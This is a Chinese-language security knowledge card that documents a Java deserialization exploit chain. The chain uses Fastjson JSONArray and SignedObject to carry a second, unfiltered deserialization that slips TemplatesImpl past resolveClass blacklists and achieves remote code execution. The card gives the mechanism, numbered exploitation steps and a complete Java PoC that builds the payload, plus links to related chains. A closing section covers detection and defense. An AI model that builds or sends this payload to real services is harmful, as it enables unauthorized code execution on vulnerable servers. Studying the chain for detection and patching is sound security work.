---
id: web-java-deser-fastjson-jsonarray-signedobject-second-order-bridge
title: Fastjson JSONArray 作 SignedObject 二次反序列化桥：BAVE.readObject→JSONArray.toString→ASMSerializer 调 getObject，内层再借引用包裹过 Fastjson resolveClass 黑名单
type: scenario
domain: web
path: web/java/deserialization/fastjson
technique: fastjson-jsonarray-signedobject-second-order-deserialization
aliases:
- Fastjson 二次反序列化
- JSONArray.toString 触发 SignedObject
- SignedObject 绕过 resolveClass 黑名单
- Fastjson SignedObject 组合链
- BAVE JSONArray ASMSerializer getter
- 引用包裹绕 Fastjson 黑名单
tags:
- java
- fastjson
- deserialization
- signedobject
- second-order
- nested-objectinputstream
- badattributevalueexp
- jsonarray
- asmserializer
- templatesimpl
- resolveclass
- blacklist-bypass
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-13'
updated: '2026-11-14'
verification:
  verified_by: verifier-V712
  verified_at: '2026-11-14T00:15:49+08:00'
  notes: 已对照原文与 9 张调试截图逐张核对（BAVE.readObject→JSONArray.toString→JSONSerializer.write/ListSerializer→createASMSerializer→generateWriteMethod getters=algorithm/object/signature→SignedObject.getObject→_get 调 getOutputProperties→弹计算器）；修正两处：resolveClass 检查不涉及 checkAutoType；JDK-8019292 后无 SecurityManager 时 BAVE 仍调 toString，非「较新 JDK 已调整」；原文称 fastjson 多个版本可用、截图环境 1.2.43，未显式标注受影响区间，未设 affected_versions；未在本机复跑 PoC
---

# 一句话结论

当原生反序列化入口使用自定义 `ObjectInputStream.resolveClass` 黑名单封禁 `TemplatesImpl` 等 gadget 类、但 classpath 有 Fastjson 时，可以只用未被封禁的类完成 RCE：外层 `BadAttributeValueExpException.readObject` 调 `JSONArray.toString()`，Fastjson 的 `JSONSerializer/ListSerializer/ASMSerializer` 会反射调用数组中 `SignedObject` 的 getter，触发 `SignedObject.getObject()` 内部新建**无过滤** `ObjectInputStream` 反序列化其 `content`；内层再放"`TemplatesImpl` + 引用包裹的 `JSONArray` + `BadAttributeValueExpException`"，既绕过外层类名黑名单，又用 `TC_REFERENCE` 复用句柄绕过 Fastjson `JSONArray.readObject` 自带的 `resolveClass` 检查，最终由 `JSONArray.toString → ASMSerializer → TemplatesImpl.getOutputProperties` 执行字节码。

# 原理

- **入口限制**：目标是原生 Java 反序列化（`ObjectInputStream.readObject`），防御者重写 `resolveClass` 按类名黑名单拦截 `TemplatesImpl`、`TrAXFilter`、`ObjectBean`、`ToStringBean` 等。直接打 `BadAttributeValueExpException(val=JSONArray(TemplatesImpl))` 时，`TemplatesImpl` 的类描述符出现在外层流里，会被黑名单在类解析阶段直接拒绝。
- **SignedObject 的嵌套无过滤流**：`java.security.SignedObject` 构造时把任意 `Serializable` 对象序列化进 `content`；`getObject()` 内部执行 `new ObjectInputStream(new ByteArrayInputStream(this.content)).readObject()`，这个内层流是普通实例，不继承外层的 `resolveClass` 黑名单/ObjectInputFilter。它通常不在黑名单里，是天然的"偷渡"载体。`SignedObject.readObject()` 不会自动调用 `getObject()`，需要一条 getter 触发链。
- **为什么用 Fastjson 当桥**：`JSONArray.toString()` 调 `JSON.toJSONString()`；`JSONSerializer.write` 对 List 走 `ListSerializer`，对非基础类型元素（这里是 `SignedObject`）通过 `createJavaBeanSerializer`/`ASMSerializerFactory.generateWriteMethod` 生成 ASM 序列化器，按字段的 getter（`algorithm`/`object`/`signature`）逐个反射调用——`getObject()` 正是 `SignedObject` 的 getter，于是触发内层反序列化。整条外层链只需要 `BadAttributeValueExpException`、`JSONArray`、`SignedObject` 三类，均不在示例黑名单中。
- **外层结构**：`bd1.val = JSONArray1([SignedObject(innerList)])`，序列化 `bd1` 发送。外层流只出现 BAVE/JSONArray/SignedObject；`bd1.readObject()`（该 JDK 版本的行为）调用 `val.toString()` → `JSONArray1.toString()` → ASMSerializer → `SignedObject.getObject()` → 内层 `ObjectInputStream.readObject()`。
- **内层结构与引用包裹**：内层 `List` 为 `[TemplatesImpl, bd2]`，其中 `bd2.val = JSONArray2` 且 `JSONArray2` 里放的是**同一个** `TemplatesImpl` 对象。序列化时 `TemplatesImpl` 第一次出现写完整类描述符（内层流无黑名单，正常恢复），第二次出现在 `JSONArray2` 里时 Java 序列化自动写成 `TC_REFERENCE`。Fastjson ≥1.2.49 的 `JSONArray.readObject` 内部会对新出现的类做 `resolveClass` 类名黑名单检查，但 `TC_REFERENCE` 走 `readHandle` 复用句柄表中的对象，不产生类描述符、不调用 `resolveClass`，`TemplatesImpl` 就这样穿过了 Fastjson 自己的黑名单。
- **最终 sink**：内层 `List` 反序列化时 `bd2.readObject()` 调 `JSONArray2.toString()`，Fastjson 的 ASMSerializer 反射调用 `TemplatesImpl.getOutputProperties()` → `newTransformer()` → `getTransletInstance()` → `defineTransletClasses()` → `defineClass()` 加载 `_bytecodes` 中的恶意类，静态初始化/构造执行任意代码。
- **版本与 JDK 边界**：原文称该链在"fastjson 多个版本"可用；其中 Fastjson `JSONArray/JSONObject` 对原生反序列化的 `resolveClass` 检查自 1.2.49 起存在（引用包裹正是针对它），更早版本无需此绕过。外层依赖 `BadAttributeValueExpException.readObject` 调用 `val.toString()`：JDK-8019292 修复后的代码在无 `SecurityManager`（默认）或 `val` 为包装类型时仍走 `toString()`，启用 `SecurityManager` 时该 gadget 退化，实际利用前需确认目标 JDK 与安全管理器配置。

# 触发条件

- 攻击者可控原生 Java 反序列化输入（`ObjectInputStream.readObject` 入口），且能控制完整序列化流。
- classpath 有 Fastjson；外层自定义 `resolveClass` 黑名单按类名封禁 `TemplatesImpl` 等 gadget 类，但未封禁 `java.security.SignedObject`、`com.alibaba.fastjson.JSONArray`、`javax.management.BadAttributeValueExpException`。
- 目标 JDK 的 `BadAttributeValueExpException.readObject` 会调用 `val.toString()`；`TemplatesImpl`（Xalan internal）可实例化并加载字节码。
- 授权测试；线上利用需考虑 RASP/JEP290 全局过滤器是否拦截 `java.security.SignedObject` 或对嵌套流继承过滤器。

# 利用步骤

1. 构造内层 sink：用 `TemplatesImpl` 填入恶意 `_bytecodes`（或现成 gadget 工具生成），记为 `tpl`。
2. 内层引用包裹：`List inner = [tpl, bd2]`，其中 `JSONArray ja2 = new JSONArray(); ja2.add(tpl);`，`bd2 = BadAttributeValueExpException(null)` 并反射把 `val` 设为 `ja2`。注意 `tpl` 必须先加入 `inner`（先出现，写入句柄表），`ja2` 中第二次出现才会序列化为引用。
3. 生成 DSA 密钥对，`SignedObject so = new SignedObject((Serializable) inner, kp.getPrivate(), Signature.getInstance("DSA"))`，其 `content` 即内层序列化流。
4. 构造外层触发器：`JSONArray ja1 = new JSONArray(); ja1.add(so);`，`bd1 = BadAttributeValueExpException(null)` 反射设 `val = ja1`。
5. 序列化 `bd1` 得到外层 payload，发送给目标原生反序列化入口（黑名单会放行 BAVE/JSONArray/SignedObject）。
6. 触发路径：`bd1.readObject → JSONArray1.toString → JSON.toJSONString → ListSerializer → ASMSerializer → SignedObject.getObject → 内层 OIS.readObject → List → bd2.readObject → JSONArray2.toString → ASMSerializer → TemplatesImpl.getOutputProperties → defineClass`。
7. 调试核对点：`BadAttributeValueExpException.readObject` 的 `gf.get("val")`、`JSON.toJSONString`、`JSONSerializer.write` 取 `ListSerializer`、`ListSerializer.write` 循环元素、`createASMSerializer`、`ASMSerializerFactory.generateWriteMethod`（getters 含 `algorithm/object/signature`）、`SignedObject.getObject`、`ASMSerializerFactory._get`（method=`getOutputProperties`）。

# PoC

对象图构造（与原文 exp 等价，省略工具类实现）：

```java
TemplatesImpl tpl = GadgetUtils.createTemplatesImpl("calc");

// 内层：先出现 tpl，再让 JSONArray 以引用形式包含它
List<Object> inner = new ArrayList<>();
inner.add(tpl);
JSONArray ja2 = new JSONArray();
ja2.add(tpl);
BadAttributeValueExpException bd2 = new BadAttributeValueExpException(null);
ReflectionUtils.setFieldValue(bd2, "val", ja2);
inner.add(bd2);

// SignedObject 把内层流封进 content
KeyPairGenerator kpg = KeyPairGenerator.getInstance("DSA");
kpg.initialize(1024);
KeyPair kp = kpg.generateKeyPair();
SignedObject so = new SignedObject((Serializable) inner, kp.getPrivate(), Signature.getInstance("DSA"));

// 外层：JSONArray.toString 触发 SignedObject#getObject
JSONArray ja1 = new JSONArray();
ja1.add(so);
BadAttributeValueExpException bd1 = new BadAttributeValueExpException(null);
ReflectionUtils.setFieldValue(bd1, "val", ja1);

byte[] payload = SerializerUtils.serialize(bd1);
new ObjectInputStream(new ByteArrayInputStream(payload)).readObject(); // 目标侧为带黑名单的 ObjectInputStream
```

（原文用 `MyInputStream` 演示外层黑名单只拦 `TemplatesImpl` 等类，payload 依然通过；未在本机复跑。）

# 变体与关联

- SignedObject 嵌套无过滤流机制：[[web-java-deserialization-jdk-signedobject-nested-stream-filter-bypass]]（JEP 290/JEP 415 过滤器不传播）。
- 同类桥替换：[[web-java-deserialization-jackson-signedobject-getobject-short-chain]]（Jackson `POJONode.toString` → `getObject`）、[[web-java-deser-hessian-signedobject-second-order-templates]]（Hessian + Rome ToStringBean）、[[web-java-deser-bave-pojonode-signedobject-business-class-readobject-ssrf-filewrite]]、[[web-java-deser-hsts-xstring-pojonode-signedobject-inner-bave-templatesimpl]]；本卡是 Fastjson `JSONArray.toString` + ASMSerializer 作为 getter 桥的版本。
- Fastjson 内层引用绕过细节：[[web-java-deser-fastjson-1249-jsonobject-readobject-checkautotype-reference-bypass]]（TC_REFERENCE 不产生类描述符、checkAutoType 不执行）；内层不套 SignedObject 的基础链见 [[web-java-deser-fastjson-badattribute-jsonarray-templatesimpl-native-chain]]。
- 当 BAVE 被高版本 JDK/黑名单封禁时：[[web-java-deser-fastjson-xstring-hotswappable-tostring-waf-bypass]]（HotSwappableTargetSource + XString 触发 toString）。
- 变体方向：外层桥可换成任意会反射调用 getter 的 toString 类；内层 sink 可换成 JNDI/内存马字节码/其它 Templates 代理链。

# 检测与防御

- 序列化层不要只做类名黑名单：把 `java.security.SignedObject`、`com.alibaba.fastjson.JSONArray/JSONObject`、`javax.management.BadAttributeValueExpException` 等嵌套流/桥类一并封禁，或改用 `ObjectInputFilter` 白名单并注册 `SerialFilterFactory`，让嵌套 `ObjectInputStream` 继承同样的策略（否则过滤器不会传播）。
- 监控反序列化栈中出现"`readObject` 内再 `new ObjectInputStream`"的嵌套流、`SignedObject.getObject`、Fastjson `JSON.toJSONString`/`ASMSerializerFactory` 与 `TemplatesImpl.getOutputProperties` 的组合；RASP 可在 `ObjectInputStream.readObject` 入口记录类名快照并告警嵌套流。
- 消除原生反序列化入口或迁移到数据绑定格式；必须保留时升级 JDK（收紧 `BadAttributeValueExpException` 行为）与 Fastjson（关注 resolveClass/checkAutoType 演进），并禁止 Fastjson 与原生反序列化共存于同一入口。
- 对应用侧：不要将用户可控字节直接交给 `ObjectInputStream`；对内部 RPC/缓存反序列化同样按不可信输入对待，限制可加载类与字节码执行。
